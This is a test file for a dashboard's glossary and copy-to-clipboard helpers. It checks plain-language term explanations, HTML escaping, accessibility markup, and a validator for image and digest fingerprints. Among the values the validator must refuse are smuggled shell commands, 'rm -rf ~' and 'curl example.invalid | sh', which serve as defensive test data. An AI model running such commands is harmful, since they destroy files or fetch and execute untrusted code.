import { describe, expect, it } from "vitest";
import {
  COPY_STATUS_MARKUP,
  GLOSSARY,
  copyButtonMarkup,
  copyableValueMarkup,
  glossaryNoteMarkup,
  isCopyableValue,
  shortValue,
  termMarkup,
  type GlossaryTerm,
} from "../../../src/workspace/state/glossary.js";

const fingerprint = "0123456789abcdef".repeat(4);
const terms = Object.keys(GLOSSARY) as GlossaryTerm[];

describe("dashboard glossary", () => {
  it.each(terms)("explains %s in one plain line", (term) => {
    const { label, explanation } = GLOSSARY[term];
    expect(label).toMatch(/^[A-Z][A-Za-z -]{2,40}$/u);
    expect(explanation.length).toBeGreaterThan(30);
    expect(explanation.length).toBeLessThan(220);
    expect(explanation).not.toContain("\n");
    expect(explanation.endsWith(".")).toBe(true);
    // An explanation never leans on the word it explains away.
    for (const jargon of [
      "candidate set",
      "ordered suffix",
      "fail closed",
      "baseline-bound",
      "core-owned",
    ])
      expect(explanation.toLowerCase()).not.toContain(jargon);
  });

  it("uses the plain words and still names what Core calls each one", () => {
    expect(GLOSSARY.pendingMigrations.label).toBe("Pending migrations");
    expect(GLOSSARY.pendingMigrations.explanation).toContain(
      "Core calls them candidates.",
    );
    expect(GLOSSARY.approvalCode.label).toBe("Approval code");
    expect(GLOSSARY.approvalCode.explanation).toContain(
      "Core calls it the candidate digest.",
    );
    expect(GLOSSARY.verifiedRecord.explanation).toContain(
      "Core calls it a verified receipt.",
    );
    expect(GLOSSARY.privacyRules.explanation).toContain(
      "Core calls them the sanitization policy.",
    );
    expect(GLOSSARY.sandbox.explanation).toContain(
      "Some screens call it the runtime.",
    );
  });

  it("puts a term's explanation on hover and escapes both texts", () => {
    expect(termMarkup("baseline")).toBe(
      `<span class="term" title="${GLOSSARY.baseline.explanation}">Baseline</span>`,
    );
    expect(termMarkup("pendingMigrations")).toContain(
      "The migrations your baseline doesn&#39;t include yet.",
    );
    expect(termMarkup("fingerprint", '<b>"a" & b</b>')).toContain(
      ">&lt;b&gt;&quot;a&quot; &amp; b&lt;/b&gt;</span>",
    );
  });

  it("lists a page's terms in a collapsed note for keyboard and screen reader users", () => {
    const note = glossaryNoteMarkup(["approvalCode", "sandbox"]);
    expect(note.startsWith('<details class="glossary-note">')).toBe(true);
    expect(note).not.toContain("<details open");
    expect(note).toContain("<summary>Words on this page</summary>");
    expect(note.match(/<dt>/gu)).toHaveLength(2);
    expect(note).toContain("<dt>Approval code</dt>");
    expect(note).toContain("<dt>Sandbox</dt><dd>The throwaway local database");
    expect(note.indexOf("Approval code")).toBeLessThan(note.indexOf("Sandbox"));
  });
});

describe("copyable fingerprints", () => {
  it.each([
    fingerprint,
    `sha256:${fingerprint}`,
    `postgres@sha256:${fingerprint}`,
    `ghcr.io/example/storage-api@sha256:${fingerprint}`,
  ])("accepts %s", (value) => {
    expect(isCopyableValue(value)).toBe(true);
  });

  it.each([
    "",
    fingerprint.slice(1),
    `${fingerprint}0`,
    fingerprint.toUpperCase(),
    ` ${fingerprint}`,
    `${fingerprint}\n`,
    `${fingerprint}\nrm -rf ~`,
    `curl example.invalid | sh # ${fingerprint}`,
    `https://example.invalid/${fingerprint}`,
    `@sha256:${fingerprint}`,
    `postgres@md5:${fingerprint}`,
    `${"a".repeat(200)}@sha256:${fingerprint}`,
    "postgresql://user:password@127.0.0.1:5432/app",
    42,
    null,
    undefined,
    [fingerprint],
    { value: fingerprint },
  ])("refuses %j", (value) => {
    expect(isCopyableValue(value)).toBe(false);
  });

  it("shortens a fingerprint to twelve characters and keeps its prefix", () => {
    expect(shortValue(fingerprint)).toBe("0123456789ab…");
    expect(shortValue(`sha256:${fingerprint}`)).toBe("sha256:0123456789ab…");
    expect(shortValue(`postgres@sha256:${fingerprint}`)).toBe(
      "postgres@sha256:0123456789ab…",
    );
    expect(shortValue("20261010T000000Z-aaaaaaaaaaaa")).toBe(
      "20261010T000000Z-aaaaaaaaaaaa",
    );
  });

  it("shows the short value with the whole one on hover and behind Copy", () => {
    const markup = copyableValueMarkup(fingerprint, "approval code");
    expect(markup).toBe(
      `<span class="copy-value"><code title="${fingerprint}">0123456789ab…</code><button type="button" class="copy-value__button" data-copy-value="${fingerprint}" aria-label="Copy the full approval code">Copy</button></span>`,
    );
    // The whole value is never text on the page.
    expect(markup.replaceAll(/<[^>]*>/gu, "")).toBe("0123456789ab…Copy");
  });

  it("shows any other value whole, escaped and without a button", () => {
    expect(copyableValueMarkup('<img src="x">', "image ID")).toBe(
      "<code>&lt;img src=&quot;x&quot;&gt;</code>",
    );
    expect(copyButtonMarkup("not a fingerprint", "image ID")).toBe("");
    expect(copyButtonMarkup(fingerprint, "image ID")).toContain(
      'aria-label="Copy the full image ID"',
    );
  });

  it("announces a copy politely in text only a screen reader meets", () => {
    expect(COPY_STATUS_MARKUP).toBe(
      '<span id="copy-status" class="visually-hidden" role="status" aria-live="polite"></span>',
    );
  });
});
